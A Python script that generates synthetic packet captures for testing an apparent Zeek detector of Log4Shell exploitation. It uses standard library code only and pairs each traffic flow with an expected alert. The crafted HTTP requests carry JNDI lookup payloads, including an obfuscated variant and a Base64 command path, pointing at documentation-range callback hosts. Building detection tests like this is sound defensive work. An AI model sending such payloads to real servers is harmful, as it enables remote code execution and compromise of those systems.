#!/usr/bin/env python3
"""Build the synthetic traces for the tests. Standard library only; no TCP checksums
(run zeek with -C).

    python3 make-trace.py [output-directory]

The web server 10.1.0.20 is local in the tests; scanners and callback hosts are
documentation addresses and names. The exploit strings have the shape of the public
CVE-2021-44228 strings; the Base64 command decodes to "echo test1".

log4j-attack.pcap, in this order:

  1. 198.51.100.9 -> 10.1.0.20   GET, User-Agent: ${jndi:ldap://203.0.113.50:1389/a}
                                 -> Attempt, CallBackIP (203.0.113.50)
  2. 198.51.100.9 -> 10.1.0.20   the same request again
                                 -> nothing new (suppressed)
  3. 10.1.0.20 -> 203.0.113.50:1389   the server connects to the callback address
                                 -> CallBack
  4. 198.51.100.10 -> 10.1.0.20  GET, X-Api-Version: ${jndi:ldap://callback.example.net:1389/x}
                                 -> Attempt; the domain goes to the Intel framework,
                                    it is not resolved
  5. 198.51.100.11 -> 10.1.0.20  GET, Referer: ${${lower:j}${lower:n}di:ldap://203.0.113.51:1389/b}
                                 (obfuscated)  -> Attempt, CallBackIP (203.0.113.51)
  6. 198.51.100.12 -> 10.1.0.20  GET /?x=${jndi:ldap://203.0.113.52:1389/Basic/Command/Base64/...}
                                 -> log4jURI, Base64Callback (decoded command in the message)
  7. 198.51.100.13 -> 10.1.0.20  POST /login?u=${jndi:ldap://203.0.113.53:1389/c}
                                 -> POST
  8. 198.51.100.14 -> 10.1.0.20  an ordinary GET          -> nothing
  9. 10.1.0.30 -> 203.0.113.50:443    same address as the callback, another port -> nothing

For the cluster test the same packets are also written in two parts:
log4j-attempts.pcap (1, 2, 4 to 8) and log4j-callback.pcap (3, 9).
"""
import os
import struct
import sys

OUT_DIR = sys.argv[1] if len(sys.argv) > 1 else os.path.dirname(os.path.abspath(__file__))
BASE_TIME = 1798761600      # fixed, so that the traces are the same on every run
SERVER = "10.1.0.20"


def ip(a):
    return bytes(int(x) for x in a.split("."))


def tcp(src, sport, dst, dport, seq, ack, flags, payload=b""):
    eth = bytes.fromhex("020000000002") + bytes.fromhex("020000000001") + b"\x08\x00"
    t = struct.pack("!HHIIBBHHH", sport, dport, seq, ack, 5 << 4, flags, 65535, 0, 0) + payload
    iph = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(t), 1, 0, 64, 6, 0, ip(src), ip(dst))
    return eth + iph + t


def flow(cli, sport, srv, dport, req, resp):
    cs, ss, out = 1000, 5000, []
    out.append(tcp(cli, sport, srv, dport, cs, 0, 0x02)); cs += 1
    out.append(tcp(srv, dport, cli, sport, ss, cs, 0x12)); ss += 1
    out.append(tcp(cli, sport, srv, dport, cs, ss, 0x10))
    out.append(tcp(cli, sport, srv, dport, cs, ss, 0x18, req)); cs += len(req)
    out.append(tcp(srv, dport, cli, sport, ss, cs, 0x18, resp)); ss += len(resp)
    out.append(tcp(cli, sport, srv, dport, cs, ss, 0x11)); cs += 1
    out.append(tcp(srv, dport, cli, sport, ss, cs, 0x11)); ss += 1
    out.append(tcp(cli, sport, srv, dport, cs, ss, 0x10))
    return out


def request(method, uri, headers=()):
    lines = ["%s %s HTTP/1.1" % (method, uri), "Host: www.example.com"] + list(headers)
    if method == "POST":
        lines.append("Content-Length: 0")
    return ("\r\n".join(lines) + "\r\n\r\n").encode()


OK = b"HTTP/1.1 200 OK\r\nServer: test\r\nContent-Type: text/html\r\nContent-Length: 16\r\n\r\n<html>ok</html>\n"
UA = "User-Agent: zeek-test/1.0"

f1 = flow("198.51.100.9", 40001, SERVER, 80, request("GET", "/", ["User-Agent: ${jndi:ldap://203.0.113.50:1389/a}"]), OK)
f2 = flow("198.51.100.9", 40002, SERVER, 80, request("GET", "/", ["User-Agent: ${jndi:ldap://203.0.113.50:1389/a}"]), OK)
f3 = flow(SERVER, 40003, "203.0.113.50", 1389, b"\x30\x0c\x02\x01\x01\x60\x07\x02\x01\x03\x04\x00\x80\x00", b"\x30\x0c\x02\x01\x01\x61\x07\x0a\x01\x00\x04\x00\x04\x00")
f4 = flow("198.51.100.10", 40004, SERVER, 80, request("GET", "/", [UA, "X-Api-Version: ${jndi:ldap://callback.example.net:1389/x}"]), OK)
f5 = flow("198.51.100.11", 40005, SERVER, 80, request("GET", "/", [UA, "Referer: ${${lower:j}${lower:n}di:ldap://203.0.113.51:1389/b}"]), OK)
f6 = flow("198.51.100.12", 40006, SERVER, 80, request("GET", "/?x=${jndi:ldap://203.0.113.52:1389/Basic/Command/Base64/ZWNobyB0ZXN0MQ==}", [UA]), OK)
f7 = flow("198.51.100.13", 40007, SERVER, 80, request("POST", "/login?u=${jndi:ldap://203.0.113.53:1389/c}", [UA]), OK)
f8 = flow("198.51.100.14", 40008, SERVER, 80, request("GET", "/index.html", [UA]), OK)
f9 = flow("10.1.0.30", 40009, "203.0.113.50", 443, b"\x16\x03\x01\x00\x05hello", b"\x15\x03\x01\x00\x02\x02\x28")


def write(name, frames):
    path = os.path.join(OUT_DIR, name)
    with open(path, "wb") as f:
        f.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1))
        for n, fr in enumerate(frames):
            f.write(struct.pack("<IIII", BASE_TIME + n // 10, (n % 10) * 100000, len(fr), len(fr)) + fr)
    print(path, len(frames), "frames")


write("log4j-attack.pcap", f1 + f2 + f3 + f4 + f5 + f6 + f7 + f8 + f9)
write("log4j-attempts.pcap", f1 + f2 + f4 + f5 + f6 + f7 + f8)
write("log4j-callback.pcap", f3 + f9)
